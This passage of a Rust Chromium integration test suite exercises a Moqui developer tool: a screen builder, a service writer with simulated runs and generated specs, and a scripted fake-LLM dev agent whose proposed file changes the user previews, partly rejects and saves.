         && document.getElementById('DevExtensionPoints').innerText.indexOf('nearest anchor is Notes') >= 0",
        WAIT,
    );
    let click_in_frame = |browser: &mut Browser, what: &str, text: &str| {
        browser.wait_for(
            what,
            &format!("[...{frame}.querySelectorAll('[data-m-src]')].some(el => el.innerText.trim() === '{text}')"),
            WAIT,
        );
        browser.eval(&format!(
            "(() => {{ const el = [...{frame}.querySelectorAll('[data-m-src]')].reverse().find(el => el.innerText.trim() === '{text}'); \
             el.dispatchEvent(new MouseEvent('click', {{bubbles: true, cancelable: true}})); return true; }})()"
        ));
    };

    // a column on the upstream list: before Save on the canvas, then saved in the site's screen-extend
    click_in_frame(&mut browser, "the list cell", "First widget");
    browser.wait_for("Add column", "!!document.getElementById('DevAddColumn')", WAIT);
    browser.click("Add column", "document.getElementById('DevAddColumn')");
    browser.wait_for("the dialog", "!!document.getElementById('DevScreenFieldName')", WAIT);
    browser.click("the name", "document.getElementById('DevScreenFieldName')");
    browser.type_text("widgetName");
    browser.eval("(() => { const input = document.getElementById('DevScreenFieldName'); input.value = ''; input.dispatchEvent(new Event('input')); return true; })()");
    browser.type_text("dueNote");
    browser.click("the title", "document.getElementById('DevScreenFieldTitle')");
    browser.type_text("Due note");
    browser.click("Add", "document.getElementById('DevScreenFieldAdd')");
    browser.wait_for(
        "the column before Save",
        &format!("{frame}.body.innerText.indexOf('Due note') >= 0"),
        WAIT,
    );
    let extend = gate
        .runtime
        .join("components/addon/my-site/screen-extend/upstream-app/screen/UpApp.xml");
    assert!(!extend.exists(), "nothing written before Save");
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    for _ in 0..100 {
        if extend.exists() {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    let extend_text = std::fs::read_to_string(&extend).unwrap();
    assert!(extend_text.contains("<form-list name=\"WidgetList\">"), "{extend_text}");
    assert!(
        extend_text.contains("<field name=\"dueNote\" after=\"widgetName\">"),
        "{extend_text}"
    );
    browser.wait_for(
        "the column after Save",
        &format!("{frame}.body.innerText.indexOf('Due note') >= 0"),
        WAIT,
    );

    // a field into the form with a field-layout: after the selected field, in its row
    browser.wait_for(
        "the form field",
        &format!("!!{frame}.querySelector('[data-m-src] input')"),
        WAIT,
    );
    browser.eval(&format!(
        "(() => {{ const inputs = [...{frame}.querySelectorAll('input')].filter(i => i.closest('[data-m-src]')); \
         const name = inputs.find(i => (i.getAttribute('name') || '').indexOf('widgetName') >= 0) || inputs[1]; \
         name.closest('[data-m-src]').dispatchEvent(new MouseEvent('click', {{bubbles: true, cancelable: true}})); return true; }})()"
    ));
    browser.wait_for("Add field", "!!document.getElementById('DevAddFormField')", WAIT);
    browser.click("Add field", "document.getElementById('DevAddFormField')");
    browser.wait_for("the dialog", "!!document.getElementById('DevScreenFieldName')", WAIT);
    browser.click("the name", "document.getElementById('DevScreenFieldName')");
    browser.type_text("note");
    browser.click("Add", "document.getElementById('DevScreenFieldAdd')");
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    for _ in 0..100 {
        if std::fs::read_to_string(&extend)
            .unwrap_or_default()
            .contains("form-single")
        {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    let extend_text = std::fs::read_to_string(&extend).unwrap();
    // the field inside the form, however the saved file is indented (it is written pretty-printed, one element a line)
    let compact: String = extend_text.lines().map(str::trim).collect();
    assert!(
        compact.contains("<form-single name=\"WidgetForm\"><field name=\"note\" after=\"widgetName\">"),
        "{extend_text}"
    );
    // the layout puts the new field in the selected field's row, before the submit button
    browser.wait_for(
        "the field in the layout",
        &format!("(() => {{ const names = [...{frame}.querySelectorAll('input, button')].map(e => e.getAttribute('name') || e.innerText.trim()); \
                  const at = names.findIndex(n => /(^|_)note$/.test(n)); const save = names.findIndex(n => n === 'Save' || /submitButton/.test(n)); \
                  const name = names.findIndex(n => /(^|_)widgetName$/.test(n)); return at > name && name >= 0 && (save < 0 || at < save); }})()"),
        WAIT,
    );

    // an unnamed container: its nearest anchor
    click_in_frame(&mut browser, "the unnamed container", "Unnamed content");
    browser.wait_for(
        "the nearest anchor",
        "(document.getElementById('DevNearestAnchor') || {innerText: ''}).innerText.indexOf('nearest anchor is Notes') >= 0",
        WAIT,
    );
    // the screen's actions in the composer: Actions before, in the site's screen-extend
    browser.click(
        "Actions before",
        "[...document.querySelectorAll('#DevSelection button')].find(b => b.innerText.trim() === 'Actions before')",
    );
    browser.click(
        "the Actions panel",
        "[...document.querySelectorAll('#DevScreenPanel button')].find(b => b.innerText.trim() === 'Actions')",
    );
    browser.wait_for(
        "the composer of the actions",
        "!!document.querySelector('#DevScreenActions #DevComposer .m-dev-block-head') \
         && document.getElementById('DevScreenActions').innerText.indexOf('before the screen') >= 0",
        WAIT,
    );

    // Add filter says why not when the list's find takes no search inputs
    click_in_frame(&mut browser, "the list cell again", "First widget");
    browser.wait_for("Add filter", "!!document.getElementById('DevAddFilter')", WAIT);
    browser.click("Add filter", "document.getElementById('DevAddFilter')");
    browser.wait_for(
        "why not",
        "(document.getElementById('DevFilterWhy') || {innerText: ''}).innerText.indexOf('search-form-inputs') >= 0",
        WAIT,
    );
    browser.press("Escape");
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    // Add section inside the named container of an unnamed label
    click_in_frame(&mut browser, "the notes label", "Notes here");
    browser.wait_for("Add section", "!!document.getElementById('DevAddSection')", WAIT);
    browser.click("Add section", "document.getElementById('DevAddSection')");
    browser.wait_for("the section dialog", "!!document.getElementById('DevIntentDo')", WAIT);
    browser.eval(
        "(() => { const inputs = document.querySelectorAll('#DevIntentDialog input'); \
         inputs[0].value = 'MoreNotes'; inputs[0].dispatchEvent(new Event('input')); \
         inputs[1].value = 'More notes'; inputs[1].dispatchEvent(new Event('input')); return true; })()",
    );
    browser.click("Add", "document.getElementById('DevIntentDo')");
    browser.wait_for(
        "the section on the canvas",
        &format!("{frame}.body.innerText.indexOf('More notes') >= 0"),
        WAIT,
    );
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    for _ in 0..100 {
        if std::fs::read_to_string(&extend)
            .unwrap_or_default()
            .contains("MoreNotes")
        {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    let extend_text = std::fs::read_to_string(&extend).unwrap();
    assert!(
        extend_text
            .lines()
            .map(str::trim)
            .collect::<String>()
            .contains("<widgets-extend name=\"Notes\" where=\"append\"><container-box name=\"MoreNotes\">"),
        "{extend_text}"
    );

    // an agent's proposal opened in the builder: the draft is the buffer, unsaved
    browser.eval(
        "localStorage.setItem('moqui.devAide.draft:component://my-site/screen-extend/upstream-app/screen/UpApp.xml', \
         JSON.stringify({ text: '<screen-extend><widgets-extend name=\"Notes\" where=\"after\"><label text=\"From the proposal\"/></widgets-extend></screen-extend>' })); true",
    );
    browser.navigate(&format!(
        "{base}/qapps/dev/Implementation/Screens/Design?page=%2Fqapps%2Fupapp"
    ));
    browser.wait_for(
        "the proposal on the canvas",
        &format!("!!document.getElementById('DevCanvasFrame') && !!{frame} && {frame}.body.innerText.indexOf('From the proposal') >= 0"),
        WAIT,
    );
    assert!(
        !std::fs::read_to_string(&extend).unwrap().contains("From the proposal"),
        "not saved"
    );
    assert_clean(&mut browser, "the screen builder");
    if let Some(dir) = std::env::var_os("MOQUI_DEV_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::PathBuf::from(dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut save = |browser: &mut Browser, name: &str| {
            browser.pump(Duration::from_millis(600));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("{name}.png")), bytes).unwrap();
        };
        save(&mut browser, "screen-builder-light");
        browser.eval("Quasar.Dark.set(true)");
        save(&mut browser, "screen-builder-dark");
        browser.eval("Quasar.Dark.set(false)");
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
        );
        save(&mut browser, "screen-builder-390");
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }
}

/// The service writer (plans/archive/design-dev-aide.md P7, 9): a site service in its view, its actions as blocks in the logic
/// composer; a block added from the palette and a chip edited, each an operation on the buffer, saved and reloaded; a
/// Try in sim lists the rows it would write, Save as spec writes the feature and Run spec passes it. The composer's block
/// tree draws 300 blocks within the measure of 9.2 (100 ms).
#[test]
fn the_service_writer_composes_tries_and_saves_a_spec_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    let site_entities = "<entities><entity entity-name=\"Thing\" package=\"mysite\"><field name=\"thingId\" type=\"id\" is-pk=\"true\"/>\
        <field name=\"thingName\" type=\"text-medium\"/></entity></entities>\n";
    let site_services = "<services>\n    <service verb=\"make\" noun=\"Thing\">\n        <in-parameters><parameter name=\"thingId\" required=\"true\"/><parameter name=\"thingName\"/></in-parameters>\n        <out-parameters><parameter name=\"thingId\"/></out-parameters>\n        <actions>\n            <set field=\"thingName\" from=\"thingName || 'unnamed'\"/>\n            <service-call name=\"create#mysite.Thing\" in-map=\"context\" out-map=\"context\"/>\n        </actions>\n    </service>\n</services>\n";
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/entity/MySiteEntities.xml", site_entities),
        ("components/addon/my-site/service/mysite/Things.xml", site_services),
    ];
    let security = include_str!("../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml").replace(
        "</entity-facade-xml>",
        r#"    <moqui.security.ArtifactGroup artifactGroupId="MY_THINGS" description="Things"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="MY_THINGS" artifactName="mysite\..*" artifactTypeEnumId="AT_SERVICE" nameIsPattern="Y" inheritAuthz="Y"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="MY_THINGS" artifactName="mysite\..*" artifactTypeEnumId="AT_ENTITY" nameIsPattern="Y" inheritAuthz="Y"/>
    <moqui.security.ArtifactGroupMember artifactGroupId="MY_THINGS" artifactName="create#mysite.Thing" artifactTypeEnumId="AT_SERVICE" nameIsPattern="N" inheritAuthz="Y"/>
    <moqui.security.ArtifactAuthz artifactAuthzId="MY_THINGS_ADMIN" userGroupId="ADMIN" artifactGroupId="MY_THINGS" authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
</entity-facade-xml>"#,
    );
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-aide-service",
        Some(&security),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    for (name, value) in [
        ("GIT_CONFIG_GLOBAL", "/dev/null"),
        ("GIT_CONFIG_NOSYSTEM", "1"),
        ("GIT_COMMITTER_NAME", "Dev Server"),
        ("GIT_COMMITTER_EMAIL", "server@example.com"),
        ("GIT_AUTHOR_NAME", "Setup"),
        ("GIT_AUTHOR_EMAIL", "setup@example.com"),
    ] {
        std::env::set_var(name, value);
    }
    let site = gate.runtime.join("components/addon/my-site");
    for args in [
        &["init", "-q", "-b", "main"][..],
        &["add", "-A"][..],
        &["commit", "-q", "-m", "Start"][..],
    ] {
        assert!(std::process::Command::new("git")
            .args(args)
            .current_dir(&site)
            .status()
            .unwrap()
            .success());
    }
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!(
        "{base}/qapps/dev/Implementation/Services/Edit?artifact=service%3Amysite.Things.make%23Thing"
    ));
    browser.wait_for(
        "the composer's blocks",
        "!!document.querySelector('#DevServiceView #DevComposer .m-dev-block-head') \
         && document.getElementById('DevComposer').innerText.indexOf('create#mysite.Thing') >= 0",
        WAIT,
    );

    // a block from the palette, after the selected one, and a chip edited
    browser.click(
        "the first block",
        "document.querySelector('#DevComposer .m-dev-block-head')",
    );
    browser.click("Add", "document.getElementById('DevComposerAdd')");
    browser.wait_for(
        "the palette",
        "!!document.querySelector('[data-palette=\"Check errors\"]')",
        WAIT,
    );
    browser.click(
        "Check errors",
        "document.querySelector('[data-palette=\"Check errors\"]')",
    );
    browser.wait_for(
        "the new block",
        "document.getElementById('DevComposer').innerText.indexOf('Check errors') >= 0",
        WAIT,
    );
    browser.wait_for("the menu closed", "!document.querySelector('.q-menu')", WAIT);
    browser.click(
        "the set's value",
        "[...document.querySelectorAll('#DevComposer .m-dev-block-chip')].find(chip => chip.innerText.indexOf(\"thingName || 'unnamed'\") >= 0)",
    );
    browser.wait_for("the chip editor", "!!document.getElementById('DevChipValue')", WAIT);
    browser.eval("(() => { const input = document.getElementById('DevChipValue'); input.select(); return true; })()");
    browser.type_text("thingName || 'nameless'");
    browser.click("Set", "document.getElementById('DevChipSet')");
    browser.wait_for(
        "the edited chip",
        "document.getElementById('DevComposer').innerText.indexOf(\"thingName || 'nameless'\") >= 0",
        WAIT,
    );
    browser.wait_for("the dialog closed", "!document.querySelector('.q-dialog')", WAIT);
    browser.click("Save", "document.getElementById('DevSave')");
    let file = site.join("service/mysite/Things.xml");
    for _ in 0..100 {
        if std::fs::read_to_string(&file).unwrap().contains("nameless") {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    let saved = std::fs::read_to_string(&file).unwrap();
    assert!(
        saved.contains("<set field=\"thingName\" from=\"thingName || 'nameless'\"/>\n            <check-errors/>"),
        "{saved}"
    );
    assert!(saved.contains("<service-call name=\"create#mysite.Thing\""), "{saved}");

    // Try in sim, then Save as spec and Run spec
    browser.click("Try", "document.getElementById('DevTryTab')");
    browser.wait_for("the Try form", "!!document.getElementById('DevTry_thingId')", WAIT);
    browser.click("thingId", "document.getElementById('DevTry_thingId')");
    browser.type_text("T-1");
    browser.click("Run in sim", "document.getElementById('DevRunInSim')");
    browser.wait_for(
        "the rows it would write",
        "!!document.getElementById('DevTryRows') && document.getElementById('DevTryRows').innerText.indexOf('mysite.Thing') >= 0 \
         && document.getElementById('DevTryRows').innerText.indexOf('nameless') >= 0",
        WAIT,
    );
    browser.click("Save as spec", "document.getElementById('DevSaveSpec')");
    browser.wait_for("Run spec", "!!document.getElementById('DevRunSpec')", WAIT);
    let spec = std::fs::read_to_string(site.join("test/Things.spec.js")).unwrap();
    assert!(
        spec.contains("call(\"mysite.Things.make#Thing\", {\"thingId\":\"T-1\"})"),
        "{spec}"
    );
    browser.click("Run spec", "document.getElementById('DevRunSpec')");
    browser.wait_for(
        "the spec passed",
        "(document.getElementById('DevSpecRun') || {innerText: ''}).innerText.indexOf('The spec passed') >= 0",
        WAIT,
    );

    // the measure of 9.2: the block tree draws 300 blocks in under 100 ms
    browser.eval(
        "window.__blocksMs = undefined; (async () => { const host = document.createElement('div'); document.body.appendChild(host); \
         const nodes = Array.from({length: 300}, (_, i) => ({ name: 'set', path: [0, i], attrs: [['field', 'f' + i], ['from', 'i + ' + i]], children: [] })); \
         const started = performance.now(); \
         const app = Vue.createApp({ render: () => Vue.h(moqui.devAide.blocks.components['m-dev-block-tree'], { nodes, parentPath: [0], readOnly: true, \
           labelFn: moqui.devAide.serviceOps.sentence }) }); \
         app.mount(host); await Vue.nextTick(); const drawn = host.querySelectorAll('.m-dev-block-head').length; const ms = performance.now() - started; \
         app.unmount(); host.remove(); window.__blocksMs = drawn === 300 ? ms : -1; })(); true",
    );
    let millis = browser
        .wait_for(
            "the 300 blocks drawn",
            "window.__blocksMs === undefined ? false : window.__blocksMs",
            WAIT,
        )
        .as_f64()
        .unwrap_or(-1.0);
    eprintln!("the block tree drew 300 blocks in {millis:.1} ms");
    assert!((0.0..100.0).contains(&millis), "300 blocks in {millis} ms");

    // a SECA rule on the service in the site's secas file, then in the ECA view
    browser.click("SECA rules", "[...document.querySelectorAll('#DevServiceView .q-tab')].find(tab => tab.innerText.indexOf('SECA rules') >= 0)");
    browser.click("Add a SECA rule", "document.getElementById('DevAddSeca')");
    browser.wait_for(
        "the unsaved rule",
        "(document.getElementById('DevServiceRules') || {innerText: ''}).innerText.indexOf('(unsaved)') >= 0",
        WAIT,
    );
    browser.click("Save", "document.getElementById('DevSave')");
    let secas = site.join("service/MySite.secas.xml");
    for _ in 0..100 {
        if secas.exists() {
            break;
        }
        browser.pump(Duration::from_millis(100));
    }
    let secas_text = std::fs::read_to_string(&secas).unwrap();
    assert!(
        secas_text.contains("<seca service=\"mysite.Things.make#Thing\" when=\"post-service\">"),
        "{secas_text}"
    );
    browser.navigate(&format!(
        "{base}/qapps/dev/Workspace?rootId=my-site&path=service/MySite.secas.xml&view=eca"
    ));
    browser.wait_for(
        "the ECA view",
        "(document.getElementById('DevEcaView') || {innerText: ''}).innerText.indexOf('seca mysite.Things.make#Thing') >= 0 && !!document.getElementById('DevComposer')",
        WAIT,
    );
    // the rule's condition against the service's last Try (thingId T-1), in the sim
    browser.click("the condition", "document.getElementById('DevEcaCondition')");
    browser.type_text("thingId == 'T-1'");
    browser.wait_for(
        "the condition written",
        "!!document.querySelector('#DevEcaView .m-dev-block-tree') && document.getElementById('DevEcaCondition').value === \"thingId == 'T-1'\"",
        WAIT,
    );
    browser.pump(Duration::from_millis(1200));
    browser.click(
        "Try the condition",
        "document.querySelector('#DevTryCondition .q-item')",
    );
    browser.wait_for(
        "the try button",
        "!!document.getElementById('DevTryConditionRun')",
        WAIT,
    );
    browser.click("Try in sim", "document.getElementById('DevTryConditionRun')");
    browser.wait_for(
        "it holds",
        "(document.getElementById('DevConditionResult') || {innerText: ''}).innerText.indexOf('It holds') >= 0",
        WAIT,
    );
    browser.navigate(&format!(
        "{base}/qapps/dev/Implementation/Rules?kind=seca&target=make%23Thing"
    ));
    browser.wait_for("the ECA list", "document.body.innerText.indexOf('mysite.Things.make#Thing') >= 0 && document.body.innerText.indexOf('my-site · site') >= 0", WAIT);
    assert_clean(&mut browser, "the service writer");
    if let Some(dir) = std::env::var_os("MOQUI_DEV_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::PathBuf::from(dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut save = |browser: &mut Browser, name: &str| {
            browser.pump(Duration::from_millis(600));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("{name}.png")), bytes).unwrap();
        };
        save(&mut browser, "eca-list-light");
        browser.navigate(&format!(
            "{base}/qapps/dev/Implementation/Services/Edit?artifact=service%3Amysite.Things.make%23Thing"
        ));
        browser.wait_for(
            "the composer",
            "!!document.querySelector('#DevComposer .m-dev-block-head')",
            WAIT,
        );
        save(&mut browser, "service-writer-light");
        browser.eval("Quasar.Dark.set(true)");
        save(&mut browser, "service-writer-dark");
        browser.eval("Quasar.Dark.set(false)");
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
        );
        save(&mut browser, "service-writer-390");
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }
}

/// A change set of the dev agent (plans/archive/design-dev-aide.md P4, 13.3) from an upstream app page: "Customize this screen"
/// opens Dev Assist, whose scripted `propose_edit` proposes a `screen-extend` of the page's form and an edit of a site
/// service; the card reads the change as artifacts and its Preview frames the page with the proposal in place (the new
/// field shows, nothing saved); Review takes it to the Workspace, where one of the service's two changes is rejected and
/// the rest saved; the approval resolves with what the user did, which the run reads.
#[test]
fn a_dev_agent_change_set_is_previewed_reviewed_and_saved_in_chromium() {
    if !crate::common::own_process() {
        return;
    }
    use moqui_llm::provider::fake::{self, Reply, Step};
    let site_services = "<services>\n    <service verb=\"get\" noun=\"Thing\">\n        <out-parameters><parameter name=\"result\"/></out-parameters>\n        <actions><set field=\"result\" value=\"first\"/></actions>\n    </service>\n\n    <service verb=\"get\" noun=\"Other\">\n        <out-parameters><parameter name=\"result\"/></out-parameters>\n        <actions><set field=\"result\" value=\"other\"/></actions>\n    </service>\n</services>\n";
    let files = [
        (
            "components/addon/my-site/component.xml",
            r#"<component name="my-site"/>"#,
        ),
        ("components/addon/my-site/service/mysite/Things.xml", site_services),
        ("components/addon/upapp/component.xml", r#"<component name="upapp"/>"#),
        (
            "components/addon/upapp/MoquiConf.xml",
            r#"<moqui-conf><screen-facade><screen location="component://webroot/screen/webroot/apps.xml">
    <subscreens-item name="upapp" menu-title="Up App" location="component://upapp/screen/UpApp.xml"/>
</screen></screen-facade></moqui-conf>"#,
        ),
        (
            "components/addon/upapp/screen/UpApp.xml",
            r#"<screen require-authentication="true" default-menu-title="Up App">
    <subscreens default-item="Edit"/>
    <widgets><subscreens-active/></widgets>
</screen>"#,
        ),
        (
            "components/addon/upapp/screen/UpApp/Edit.xml",
            r#"<screen require-authentication="true" default-menu-title="Edit">
    <actions><entity-find-one entity-name="moqui.basic.EnumerationType" value-field="enumType">
        <field-map field-name="enumTypeId" value="UP_GATE"/></entity-find-one></actions>
    <widgets>
        <form-single name="EditEnumType" map="enumType">
            <field name="enumTypeId"><default-field><hidden/></default-field></field>
            <field name="description"><default-field title="Description"><text-line/></default-field></field>
        </form-single>
    </widgets>
</screen>"#,
        ),
    ];
    let records = |text: &str| -> String {
        text.split_once("<entity-facade-xml type=\"seed\">")
            .map_or("", |(_, rest)| rest)
            .replace("</entity-facade-xml>", "")
    };
    let data = format!(
        r#"<entity-facade-xml type="seed">
        <moqui.llm.LlmEndpoint llmEndpointId="gate-dev" protocol="fake" description="Gate dev fake" isLocal="Y"/>
        <moqui.llm.LlmModel modelId="gate-dev-fast" llmEndpointId="gate-dev" providerModel="fake-fast" tier="fast" contextWindow="32768"/>
        <moqui.llm.LlmFeatureBinding featureId="assist" modelId="gate-dev-fast" reasoningLevel="none"/>
        <moqui.basic.EnumerationType enumTypeId="UP_GATE" description="The gate type"/>
        <moqui.security.ArtifactGroup artifactGroupId="UP_GATE" description="Up app screens"/>
        <moqui.security.ArtifactGroupMember artifactGroupId="UP_GATE" artifactName="component://upapp/.*"
            nameIsPattern="Y" artifactTypeEnumId="AT_XML_SCREEN" inheritAuthz="Y"/>
        <moqui.security.ArtifactAuthz artifactAuthzId="UP_GATE_ADMIN" userGroupId="ADMIN" artifactGroupId="UP_GATE"
            authzTypeEnumId="AUTHZT_ALWAYS" authzActionEnumId="AUTHZA_ALL"/>
        {}{}</entity-facade-xml>"#,
        records(include_str!(
            "../../../runtime/components/dev/dev-aide/data/DevAideSecurityData.xml"
        )),
        common::dev_agent_rows(),
    );
    let dev_aide = std::fs::canonicalize(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../runtime/components/dev/dev-aide"
    ))
    .unwrap();
    let gate = common::start_with_files_and_links(
        "browser-dev-change-set",
        Some(&data),
        &[
            ("moqui_conf__instance__purpose", "dev"),
            ("moqui_conf__dev_aide__site_component", "my-site"),
            // upstream components are locked, for the extensions this makes instead
            ("moqui_conf__dev_aide__developed_default", "false"),
        ],
        &files,
        &[(dev_aide.to_str().unwrap(), "components/dev/dev-aide")],
    );
    fake::clear("gate-dev");
    let base = format!("http://{}", gate.server.address());
    let mut browser = Browser::launch();
    sign_in(&mut browser, &base);
    browser.navigate(&format!("{base}/qapps/upapp/Edit"));
    browser.wait_for(
        "the page and the Assist bootstrap",
        "!!document.getElementById('m-assist-button') && !!moqui.assist.state.bootstrap && !!moqui.webrootVue && !moqui.webrootVue.loading",
        WAIT,
    );
    browser.eval("moqui.assist.openDrawer(true), moqui.assist.loadPrompts(true), true");
    // Customize this screen: Dev Assist on this page. With the screen builder's beside it, it is in the drawer's menu, which
    // has both once their agents are read.
    browser.wait_for(
        "the drawer with its page actions read",
        "!!document.getElementById('m-assist-menu') && (moqui.assist.state.prompts.pageActions || []).length > 1",
        WAIT,
    );
    browser.eval("document.getElementById('m-assist-menu').click(); true");
    browser.wait_for(
        "Customize this screen",
        "!!document.querySelector('.q-menu [data-assist-page-action=dev]') && !!document.querySelector('.q-menu [data-assist-page-action=\"dev/Implementation/Screens/Design\"]')",
        WAIT,
    );
    browser.eval("document.querySelector('[data-assist-page-action=dev]').click(); true");
    browser.wait_for("the dev agent", "moqui.assist.state.agentId === 'dev'", WAIT);

    let call = |id: &str, name: &str, arguments: serde_json::Value| {
        Reply::steps(vec![
            Step::Tool {
                id: id.to_string(),
                name: name.to_string(),
                arguments: arguments.to_string(),
                pieces: 2,
            },
            Step::Finish("tool_calls".to_string()),
        ])
    };
    let extend = "<screen-extend>\n    <form-single name=\"EditEnumType\">\n        <field name=\"extraNote\" after=\"description\"><default-field title=\"Extra Note\"><text-line/></default-field></field>\n    </form-single>\n</screen-extend>\n";
    fake::script(
        "gate-dev",
        vec![
            call("s1", "skill", serde_json::json!({"name": "moqui-dev"})),
            call(
                "p1",
                "propose_edit",
                serde_json::json!({"summary": "Add Extra Note to the form, and change the site's two results",
                "files": [
                    {"file": "component://my-site/screen-extend/upapp/screen/UpApp/Edit.xml", "text": extend},
                    {"file": "component://my-site/service/mysite/Things.xml", "edits": [
                        {"old": "value=\"first\"", "new": "value=\"second\""},
                        {"old": "value=\"other\"", "new": "value=\"another\""}]}
                ]}),
            ),
            Reply::text("Done: you reviewed and saved the change set."),
        ],
    );
    browser.eval(
        "(() => { const input = document.querySelector('#m-assist-composer textarea'); input.focus(); return true; })()",
    );
    browser.type_text("Add an Extra Note field to this form");
    browser.press("Enter");
    // the card reads the change as artifacts and files
    browser.wait_for(
        "the change set's card",
        "(() => { const el = document.querySelector('[data-assist-change-set]'); return !!el && el.innerText.indexOf('Extra Note') >= 0 \
         && el.innerText.indexOf('Things.xml') >= 0 && !!document.querySelector('[data-assist-action=approve]'); })()",
        WAIT,
    );
    assert_eq!(
        browser.eval("document.querySelector('[data-assist-action=approve]').innerText.trim()"),
        "Accept all"
    );
    // Preview: the page in a frame with the proposal in place; nothing saved
    browser.click(
        "Preview",
        "document.querySelector('[data-assist-action=preview-change-set]')",
    );
    browser.wait_for(
        "the preview with the new field",
        "(() => { const frame = document.querySelector('[data-assist-change-preview]'); const doc = frame && frame.contentDocument; \
         return !!doc && !!doc.body && doc.body.innerText.indexOf('Extra Note') >= 0; })()",
        WAIT,
    );
    assert!(!gate
        .runtime
        .join("components/addon/my-site/screen-extend/upapp/screen/UpApp/Edit.xml")
        .exists());
    // Review: the Workspace with each file as a merge, one change of the service rejected, the rest saved
    browser.click("Review", "document.querySelector('[data-assist-action=edit]')");
    browser.wait_for(
        "the review in the Workspace",
        "!!document.getElementById('DevReview') && document.querySelectorAll('#DevReview [data-review-file] .cm-editor').length === 2",
        WAIT,
    );
    browser.wait_for(
        "the service's two changes",
        "document.querySelectorAll('[data-review-file=\"service/mysite/Things.xml\"] .cm-chunkButtons button[name=reject]').length === 2",
        WAIT,
    );
    // the merge view's buttons act on mousedown
    browser.eval(
        "(() => { const button = document.querySelector('[data-review-file=\"service/mysite/Things.xml\"] .cm-chunkButtons button[name=reject]'); \
         button.dispatchEvent(new MouseEvent('mousedown', {bubbles: true, cancelable: true, button: 0})); return true; })()",
    );
    browser.wait_for(
        "one change left in the service",
        "document.querySelectorAll('[data-review-file=\"service/mysite/Things.xml\"] .cm-chunkButtons button[name=reject]').length === 1",
        WAIT,
    );
    if let Some(dir) = std::env::var_os("MOQUI_DEV_SHOTS") {
        use base64::Engine as _;
        let dir = std::path::PathBuf::from(dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut save = |browser: &mut Browser, name: &str| {
            browser.pump(Duration::from_millis(600));
            let shot = browser.call("Page.captureScreenshot", serde_json::json!({"format": "png"}));
            let bytes = base64::engine::general_purpose::STANDARD
                .decode(shot["data"].as_str().unwrap())
                .unwrap();
            std::fs::write(dir.join(format!("{name}.png")), bytes).unwrap();
        };
        save(&mut browser, "review-light");
        browser.eval("Quasar.Dark.set(true)");
        save(&mut browser, "review-dark");
        browser.eval("Quasar.Dark.set(false)");
        browser.call(
            "Emulation.setDeviceMetricsOverride",
            serde_json::json!({"width": 390, "height": 844, "deviceScaleFactor": 1, "mobile": true}),
        );
        save(&mut browser, "review-390");
        browser.call("Emulation.clearDeviceMetricsOverride", serde_json::json!({}));
    }
    // the button is below the merge views, out of the window: pressed from the page
    browser.eval("document.getElementById('DevReviewSave').click(), true");
    browser.wait_for(
        "the review saved and closed",
        "!document.getElementById('DevReview')",
        WAIT,
    );
    let things = gate.runtime.join("components/addon/my-site/service/mysite/Things.xml");
    let deadline = std::time::Instant::now() + WAIT;
    while std::time::Instant::now() < deadline
        && !std::fs::read_to_string(&things).unwrap_or_default().contains("another")
    {
        browser.pump(Duration::from_millis(200));
    }
    let saved = std::fs::read_to_string(&things).unwrap();
    assert!(
        saved.contains("value=\"first\"") && saved.contains("value=\"another\""),
        "{saved}"
    );
    assert!(gate
        .runtime
        .join("components/addon/my-site/screen-extend/upapp/screen/UpApp/Edit.xml")
        .exists());
    // the approval resolved with what the user did
    let factory = std::sync::Arc::clone(gate.server.factory());
    let result = loop {
        let found = {
            let context = factory.new_context();
            let _entered = context.enter();
            let _authz = context.disable_authz();
            factory
                .entity()
                .unwrap()
                .find("moqui.agent.AgentApproval")
                .unwrap()
                .eq("targetKind", moqui_lib::object::Value::string("file"))
                .list()
                .unwrap()
                .values()
                .first()
